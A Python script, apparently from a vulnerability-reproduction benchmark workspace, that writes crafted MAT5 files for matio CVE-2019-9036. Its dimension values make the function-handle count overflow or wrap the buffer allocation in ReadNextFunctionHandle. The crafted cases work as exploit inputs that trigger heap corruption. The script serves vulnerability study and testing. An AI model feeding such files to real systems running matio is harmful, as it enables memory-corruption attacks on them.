#!/usr/bin/env python3
"""Generate MAT5 function-handle probe files for matio.cve-2019-9036.

Each file is a minimal MAT5 file with one MAT_C_FUNCTION (class 16) element
whose rank and int32 dimensions are chosen to probe ReadNextFunctionHandle
in src/mat5.c: nfunctions = product(dims), the buffer is
malloc(nfunctions*sizeof(matvar_t*)) and the loop writes nfunctions entries.
The header is copied from the dataset PoC; the element carries array flags
(class 16), a dimensions subelement (miINT32) and an empty name, and the
miMATRIX size field is recomputed.  Usage: fnhandle_make_cases.py OUTDIR
"""
import struct, sys
from pathlib import Path

POC = Path(sys.argv[2]) if len(sys.argv) > 2 else Path(
    "/local0/rcs/xl3704/secb_examiner_work/scratch/matio.cve-2019-9036/poc.mat")
HEADER = POC.read_bytes()[:128]

def tag(dtype, nbytes):
    return struct.pack("<II", dtype, nbytes)

def element(dims):
    # array flags subelement: miUINT32(6), 8 bytes, class=16 (FUNCTION)
    flags = tag(6, 8) + struct.pack("<II", 16, 0)
    # dimensions subelement: miINT32(5), rank*4 bytes
    rank = len(dims)
    dimblock = tag(5, rank * 4) + b"".join(struct.pack("<i", d & 0xffffffff if d < (1<<31) else d-(1<<32)) for d in dims)
    # pad dims to 8-byte boundary
    if len(dimblock) % 8:
        dimblock += b"\x00" * (8 - len(dimblock) % 8)
    # name subelement: miINT8(1), 0 bytes (empty)
    name = tag(1, 0)
    content = flags + dimblock + name
    return tag(14, len(content)) + content  # miMATRIX(14)

CASES = {
    # name: (rank implied by len(dims), dims)
    "c_valid1":      [1, 1],                                   # nfunctions=1, valid small
    "c_valid3":      [1, 3],                                   # nfunctions=3
    "c_zerodim":     [0, 5],                                   # nfunctions=0 (a zero dim)
    "c_overflow0":   [2147483648, 2147483648, 4],             # 2^31*2^31*4 = 2^66 -> nfunctions mod 2^64 = 0
    "c_overflow_big":[2147483648, 2147483648, 3],             # nfunctions=3*2^62 > SIZE_MAX/8, alloc*8 overflows
    "c_wrap1024":    [2251002818, 4097450240, 2],             # product wraps to nfunctions=1024 (<=SIZE_MAX/8)
    "c_wrap262144":  [4012458640, 2298683392, 2],             # product wraps to nfunctions=262144
    "c_big_noovf":   [1000000, 1],                            # nfunctions=1e6, alloc 8MB, no overflow
}

def main():
    outdir = Path(sys.argv[1]); outdir.mkdir(parents=True, exist_ok=True)
    for name, dims in CASES.items():
        data = HEADER + element(dims)
        (outdir / (name + ".mat")).write_bytes(data)
    print(f"wrote {len(CASES)} cases to {outdir}")

if __name__ == "__main__":
    main()
